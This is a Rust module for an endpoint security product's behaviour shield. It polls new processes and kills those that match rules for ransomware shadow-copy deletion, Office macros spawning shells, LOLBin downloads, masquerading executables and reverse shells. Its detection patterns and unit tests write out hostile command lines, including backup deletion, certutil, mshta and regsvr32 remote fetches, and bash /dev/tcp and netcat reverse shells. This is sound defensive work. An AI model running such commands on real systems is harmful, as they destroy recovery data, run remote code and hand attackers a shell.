//! # ss-behavior — behaviour shield (user mode)
//!
//! Watches process creation (polling, 1 s) and evaluates each new process
//! against data-driven rules. Rules that indicate an attack in progress
//! (shadow-copy deletion, Office spawning a shell, download-and-execute via
//! built-in tools, masquerading executables in download folders, reverse
//! shells) **terminate** the process; weaker signals only alert.
//!
//! Limits (user mode, see ADR-0011): a process that finishes within the
//! polling interval can be missed, and termination happens after the process
//! started. Pre-execution blocking needs the kernel driver (Phase 2b).
//!
//! The rule engine is pure ([`evaluate`] on a [`ProcInfo`]) and fully unit
//! tested; [`Monitor`] adapts `sysinfo` snapshots to it.

#[cfg(windows)]
pub mod persistence;

use ss_core::verdict::ThreatLevel;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use sysinfo::{Pid, ProcessRefreshKind, ProcessesToUpdate, System, UpdateKind};

/// What a rule does.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Action {
    /// Record and notify only.
    Alert,
    /// Terminate the process, then record and notify.
    Kill,
}

/// A process as seen by the rules.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ProcInfo {
    /// Process id.
    pub pid: u32,
    /// Lower-case image name (`powershell.exe`).
    pub name: String,
    /// Full image path, if readable.
    pub exe: Option<PathBuf>,
    /// Command line joined with spaces.
    pub cmdline: String,
    /// Lower-case parent image name.
    pub parent_name: Option<String>,
    /// Start time (Unix seconds).
    pub start_time: u64,
}

/// One behaviour rule.
#[derive(Debug, Clone, Copy)]
pub struct Rule {
    /// Stable id (`BH-001`).
    pub id: &'static str,
    /// Detection name shown to the user.
    pub name: &'static str,
    /// Severity.
    pub level: ThreatLevel,
    /// Response.
    pub action: Action,
    /// One-line explanation.
    pub description: &'static str,
    matches: fn(&ProcInfo) -> bool,
}

const OFFICE: &[&str] = &[
    "winword", "excel", "powerpnt", "outlook", "msaccess", "mspub", "onenote", "visio",
];
const SHELLS: &[&str] = &[
    "cmd",
    "powershell",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "bitsadmin",
    "certutil",
];
const SCRIPT_HOSTS: &[&str] = &["wscript", "cscript", "mshta"];
const DOC_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "zip",
];
const EXEC_EXTS: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd"];

fn stem(name: &str) -> &str {
    name.strip_suffix(".exe").unwrap_or(name)
}

fn is(p: &ProcInfo, names: &[&str]) -> bool {
    names.contains(&stem(&p.name))
}

fn parent_is(p: &ProcInfo, names: &[&str]) -> bool {
    p.parent_name
        .as_deref()
        .is_some_and(|n| names.contains(&stem(n)))
}

fn cmd_lc(p: &ProcInfo) -> String {
    p.cmdline.to_ascii_lowercase()
}

/// All of `words` appear in `hay`, in order.
fn in_order(hay: &str, words: &[&str]) -> bool {
    let mut rest = hay;
    for w in words {
        match rest.find(w) {
            Some(i) => rest = &rest[i + w.len()..],
            None => return false,
        }
    }
    true
}

/// Paths an unprivileged user (or a downloaded payload) can write to.
pub fn user_writable(path: &Path) -> bool {
    let s = path
        .to_string_lossy()
        .to_ascii_lowercase()
        .replace('\\', "/");
    [
        "/users/",
        "/appdata/",
        "/temp/",
        "/tmp/",
        "/downloads/",
        "/programdata/",
        "/home/",
        "/dev/shm/",
        "/var/tmp/",
    ]
    .iter()
    .any(|d| s.contains(d))
}

fn longest_base64(s: &str) -> usize {
    let (mut best, mut cur) = (0, 0);
    for c in s.chars() {
        if c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

fn encoded_powershell(p: &ProcInfo) -> bool {
    let c = cmd_lc(p);
    is(p, &["powershell", "pwsh"])
        && (c.contains(" -enc")
            || c.contains(" -e ")
            || c.contains(" -ec ")
            || c.contains("encodedcommand"))
        && longest_base64(&p.cmdline) >= 60
}

/// Rules, most severe first. `evaluate` returns the first match.
pub const RULES: &[Rule] = &[
    Rule {
        id: "BH-001",
        name: "Behavior.ShadowCopyDeletion",
        level: ThreatLevel::Malicious,
        action: Action::Kill,
        description: "Deletes Volume Shadow Copies or disables recovery — typical first step of ransomware",
        matches: |p| {
            let c = cmd_lc(p);
            in_order(&c, &["vssadmin", "delete", "shadows"])
                || in_order(&c, &["wmic", "shadowcopy", "delete"])
                || in_order(&c, &["wbadmin", "delete", "catalog"])
                || in_order(&c, &["wbadmin", "delete", "systemstatebackup"])
                || in_order(&c, &["bcdedit", "recoveryenabled", "no"])
                || (c.contains("win32_shadowcopy") && c.contains("delete"))
        },
    },
    Rule {
        id: "BH-002",
        name: "Behavior.OfficeSpawnsShell",
        level: ThreatLevel::Malicious,
        action: Action::Kill,
        description: "An Office application started a shell or script host — typical of malicious macros",
        matches: |p| parent_is(p, OFFICE) && is(p, SHELLS),
    },
    Rule {
        id: "BH-003",
        name: "Behavior.EncodedPowerShellFromScriptHost",
        level: ThreatLevel::Malicious,
        action: Action::Kill,
        description: "Obfuscated (encoded) PowerShell started by a script host or Office",
        matches: |p| encoded_powershell(p) && (parent_is(p, SCRIPT_HOSTS) || parent_is(p, OFFICE)),
    },
    Rule {
        id: "BH-004",
        name: "Behavior.LolbinDownload",
        level: ThreatLevel::Malicious,
        action: Action::Kill,
        description: "A built-in Windows tool is used to download or run remote code",
        matches: |p| {
            let c = cmd_lc(p);
            let remote = c.contains("http://") || c.contains("https://");
            (is(p, &["certutil"]) && (c.contains("-urlcache") || c.contains("/urlcache")) && remote)
                || (is(p, &["bitsadmin"]) && c.contains("/transfer") && remote)
                || (is(p, &["mshta"]) && (remote || c.contains("javascript:") || c.contains("vbscript:")))
                || (is(p, &["regsvr32"]) && c.contains("/i:") && remote)
                || (is(p, &["rundll32"]) && c.contains("javascript:"))
        },
    },
    Rule {
        id: "BH-005",
        name: "Behavior.MasqueradingExecutable",
        level: ThreatLevel::Malicious,
        action: Action::Kill,
        description: "A program disguised as a document (double extension or right-to-left trick) runs from a user folder",
        matches: |p| {
            let Some(exe) = &p.exe else { return false };
            let file = exe.file_name().map(|f| f.to_string_lossy().to_ascii_lowercase()).unwrap_or_default();
            if file.contains('\u{202e}') {
                return true;
            }
            let parts: Vec<&str> = file.split('.').collect();
            parts.len() >= 3
                && EXEC_EXTS.contains(&parts[parts.len() - 1])
                && DOC_EXTS.contains(&parts[parts.len() - 2])
                && user_writable(exe)
        },
    },
    Rule {
        id: "BH-006",
        name: "Behavior.ReverseShell",
        level: ThreatLevel::Malicious,
        action: Action::Kill,
        description: "Interactive shell redirected to a network connection",
        matches: |p| {
            let c = cmd_lc(p);
            (c.contains("/dev/tcp/") && c.contains("-i"))
                || ((c.contains("nc ") || c.contains("ncat ")) && (c.contains(" -e /bin/") || c.contains(" -c /bin/")))
        },
    },
    Rule {
        id: "BH-101",
        name: "Behavior.EncodedPowerShell",
        level: ThreatLevel::Suspicious,
        action: Action::Alert,
        description: "Obfuscated (encoded) PowerShell command — sometimes legitimate administration",
        matches: encoded_powershell,
    },
];

/// First matching rule for `p`.
pub fn evaluate(p: &ProcInfo) -> Option<&'static Rule> {
    RULES.iter().find(|r| (r.matches)(p))
}

/// A rule hit.
#[derive(Debug, Clone)]
pub struct Detection {
    /// The process.
    pub process: ProcInfo,
    /// The rule.
    pub rule: &'static Rule,
    /// Whether termination succeeded (for `Kill` rules).
    pub killed: bool,
}

/// Polls the process table and applies the rules to new processes.
pub struct Monitor {
    sys: System,
    seen: HashSet<(u32, u64)>,
    own_pid: u32,
    /// Accumulated bytes written per pid since the previous poll (for
    /// ransomware suspect ranking).
    pub written: HashMap<u32, u64>,
}

impl std::fmt::Debug for Monitor {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Monitor")
            .field("known", &self.seen.len())
            .finish_non_exhaustive()
    }
}

impl Default for Monitor {
    fn default() -> Self {
        Self::new()
    }
}

fn refresh_kind() -> ProcessRefreshKind {
    ProcessRefreshKind::nothing()
        .with_cmd(UpdateKind::OnlyIfNotSet)
        .with_exe(UpdateKind::OnlyIfNotSet)
        .with_disk_usage()
}

/// Real processes only: on Linux, sysinfo also lists every thread as a task
/// with its own id, and killing a thread id terminates the whole process. A
/// thread of the service itself must therefore never be a candidate (found by
/// the service tests, where a busy writer thread was picked as a suspect).
fn is_process(p: &sysinfo::Process) -> bool {
    p.thread_kind().is_none()
}

impl Monitor {
    /// New monitor; processes already running at start are recorded as seen
    /// (they are checked once by [`Monitor::sweep_existing`] instead).
    pub fn new() -> Self {
        let mut sys = System::new();
        sys.refresh_processes_specifics(ProcessesToUpdate::All, true, refresh_kind());
        let seen = sys
            .processes()
            .iter()
            .map(|(pid, p)| (pid.as_u32(), p.start_time()))
            .collect();
        Self {
            sys,
            seen,
            own_pid: std::process::id(),
            written: HashMap::new(),
        }
    }

    fn info(&self, pid: Pid) -> Option<ProcInfo> {
        let p = self.sys.process(pid).filter(|p| is_process(p))?;
        let parent_name = p
            .parent()
            .and_then(|pp| self.sys.process(pp))
            .map(|pp| pp.name().to_string_lossy().to_ascii_lowercase());
        Some(ProcInfo {
            pid: pid.as_u32(),
            name: p.name().to_string_lossy().to_ascii_lowercase(),
            exe: p.exe().map(Path::to_path_buf),
            cmdline: p
                .cmd()
                .iter()
                .map(|a| a.to_string_lossy())
                .collect::<Vec<_>>()
                .join(" "),
            parent_name,
            start_time: p.start_time(),
        })
    }

    fn respond(&self, info: ProcInfo, rule: &'static Rule) -> Detection {
        let killed = rule.action == Action::Kill && self.kill(info.pid);
        Detection {
            process: info,
            rule,
            killed,
        }
    }

    /// Refresh and evaluate processes that appeared since the last call.
    pub fn poll(&mut self) -> Vec<Detection> {
        self.sys
            .refresh_processes_specifics(ProcessesToUpdate::All, true, refresh_kind());
        self.written = self
            .sys
            .processes()
            .iter()
            .map(|(pid, p)| (pid.as_u32(), p.disk_usage().written_bytes))
            .collect();
        let mut new = Vec::new();
        for (pid, p) in self.sys.processes() {
            if self.seen.insert((pid.as_u32(), p.start_time())) {
                new.push(*pid);
            }
        }
        let alive: HashSet<(u32, u64)> = self
            .sys
            .processes()
            .iter()
            .map(|(pid, p)| (pid.as_u32(), p.start_time()))
            .collect();
        self.seen.retain(|k| alive.contains(k));
        new.into_iter()
            .filter_map(|pid| {
                let info = self.info(pid)?;
                let rule = evaluate(&info)?;
                Some(self.respond(info, rule))
            })
            .collect()
    }

    /// Evaluate every running process once (service start).
    pub fn sweep_existing(&mut self) -> Vec<Detection> {
        let pids: Vec<Pid> = self.sys.processes().keys().copied().collect();
        pids.into_iter()
            .filter_map(|pid| {
                let info = self.info(pid)?;
                let rule = evaluate(&info)?;
                Some(self.respond(info, rule))
            })
            .collect()
    }

    /// Processes that wrote the most since the previous poll and run from a
    /// user-writable location: ransomware suspects, most active first.
    pub fn top_writers(&self, min_bytes: u64) -> Vec<(ProcInfo, u64)> {
        let mut v: Vec<(ProcInfo, u64)> = self
            .written
            .iter()
            .filter(|(pid, b)| **b >= min_bytes && **pid != self.own_pid)
            .filter_map(|(pid, b)| self.info(Pid::from_u32(*pid)).map(|i| (i, *b)))
            .filter(|(i, _)| i.exe.as_deref().is_some_and(user_writable))
            .collect();
        v.sort_by_key(|x| std::cmp::Reverse(x.1));
        v
    }

    /// Terminate `pid` (used for ransomware suspects).
    /// Refuses this process and thread entries.
    pub fn kill(&self, pid: u32) -> bool {
        pid != self.own_pid
            && self
                .sys
                .process(Pid::from_u32(pid))
                .is_some_and(|p| is_process(p) && p.kill())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn p(name: &str, cmd: &str, parent: Option<&str>) -> ProcInfo {
        ProcInfo {
            pid: 42,
            name: name.into(),
            cmdline: cmd.into(),
            parent_name: parent.map(Into::into),
            ..ProcInfo::default()
        }
    }

    fn rule(info: &ProcInfo) -> Option<&'static str> {
        evaluate(info).map(|r| r.id)
    }

    #[test]
    fn shadow_copy_deletion() {
        assert_eq!(
            rule(&p(
                "vssadmin.exe",
                "vssadmin.exe Delete Shadows /All /Quiet",
                Some("cmd.exe")
            )),
            Some("BH-001")
        );
        assert_eq!(
            rule(&p("wmic.exe", "wmic shadowcopy delete", None)),
            Some("BH-001")
        );
        assert_eq!(
            rule(&p(
                "bcdedit.exe",
                "bcdedit /set {default} recoveryenabled No",
                None
            )),
            Some("BH-001")
        );
        assert_eq!(
            rule(&p("vssadmin.exe", "vssadmin list shadows", None)),
            None,
            "listing is fine"
        );
    }

    #[test]
    fn office_spawning_shells() {
        assert_eq!(
            rule(&p("powershell.exe", "powershell -nop", Some("winword.exe"))),
            Some("BH-002")
        );
        assert_eq!(
            rule(&p(
                "cmd.exe",
                "cmd /c whoami",
                Some("EXCEL.EXE".to_ascii_lowercase().as_str())
            )),
            Some("BH-002")
        );
        assert_eq!(
            rule(&p(
                "powershell.exe",
                "powershell -nop",
                Some("explorer.exe")
            )),
            None
        );
        assert_eq!(
            rule(&p("splwow64.exe", "splwow64", Some("winword.exe"))),
            None,
            "printing helper is fine"
        );
    }

    #[test]
    fn encoded_powershell() {
        let enc = format!(
            "powershell -NoP -W Hidden -enc {}",
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi".repeat(2)
        );
        assert_eq!(
            rule(&p("powershell.exe", &enc, Some("wscript.exe"))),
            Some("BH-003")
        );
        let r = evaluate(&p("powershell.exe", &enc, Some("explorer.exe"))).unwrap();
        assert_eq!(
            (r.id, r.action),
            ("BH-101", Action::Alert),
            "admins sometimes do this: alert only"
        );
        assert_eq!(
            rule(&p(
                "powershell.exe",
                "powershell -ExecutionPolicy Bypass -File build.ps1",
                None
            )),
            None
        );
    }

    #[test]
    fn lolbin_downloads() {
        assert_eq!(
            rule(&p(
                "certutil.exe",
                "certutil -urlcache -split -f http://x/a.exe a.exe",
                None
            )),
            Some("BH-004")
        );
        assert_eq!(
            rule(&p("mshta.exe", "mshta https://evil/x.hta", None)),
            Some("BH-004")
        );
        assert_eq!(
            rule(&p(
                "regsvr32.exe",
                "regsvr32 /s /n /u /i:http://x/s.sct scrobj.dll",
                None
            )),
            Some("BH-004")
        );
        assert_eq!(
            rule(&p("certutil.exe", "certutil -hashfile a.iso SHA256", None)),
            None
        );
    }

    #[test]
    fn masquerading_executable() {
        let mut x = p("invoice.pdf.exe", "", Some("explorer.exe"));
        x.exe = Some(PathBuf::from(r"C:\Users\anna\Downloads\invoice.pdf.exe"));
        assert_eq!(rule(&x), Some("BH-005"));
        x.exe = Some(PathBuf::from(r"C:\Program Files\Vendor\report.pdf.exe"));
        assert_eq!(rule(&x), None, "outside user-writable folders");
        x.exe = Some(PathBuf::from("/home/anna/Downloads/cv\u{202e}fdp.exe"));
        assert_eq!(rule(&x), Some("BH-005"));
    }

    #[test]
    fn reverse_shell() {
        assert_eq!(
            rule(&p("bash", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", None)),
            Some("BH-006")
        );
        assert_eq!(
            rule(&p("nc", "nc -e /bin/sh 10.0.0.1 4444", None)),
            Some("BH-006")
        );
        assert_eq!(rule(&p("bash", "bash -c 'echo hi'", None)), None);
    }

    #[test]
    fn rule_ids_unique_and_kill_rules_are_malicious() {
        let mut ids: Vec<_> = RULES.iter().map(|r| r.id).collect();
        ids.sort_unstable();
        ids.dedup();
        assert_eq!(ids.len(), RULES.len());
        assert!(RULES
            .iter()
            .filter(|r| r.action == Action::Kill)
            .all(|r| r.level == ThreatLevel::Malicious));
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn own_threads_are_never_candidates() {
        let (tx, rx) = std::sync::mpsc::channel::<()>();
        let t = std::thread::spawn(move || {
            let _ = rx.recv();
        });
        let m = Monitor::new();
        let me = std::process::id();
        let tids: Vec<u32> = std::fs::read_dir(format!("/proc/{me}/task"))
            .unwrap()
            .flatten()
            .filter_map(|e| e.file_name().to_string_lossy().parse().ok())
            .filter(|tid| *tid != me)
            .collect();
        for tid in tids {
            assert!(m.info(Pid::from_u32(tid)).is_none());
            assert!(
                !m.kill(tid),
                "thread {tid} of this process must not be killable"
            );
        }
        assert!(!m.kill(me));
        tx.send(()).unwrap();
        t.join().unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn monitor_kills_a_matching_process() {
        let mut m = Monitor::new();
        // A harmless process whose command line matches BH-001.
        let mut child = std::process::Command::new("sh")
            .args(["-c", "sleep 30 # vssadmin delete shadows /all"])
            .spawn()
            .unwrap();
        let mut hit = None;
        for _ in 0..30 {
            if let Some(d) = m.poll().into_iter().find(|d| d.process.pid == child.id()) {
                hit = Some(d);
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
        let d = hit.expect("detected");
        assert_eq!(d.rule.id, "BH-001");
        assert!(d.killed);
        let status = child.wait().unwrap();
        assert!(!status.success(), "terminated");
    }
}
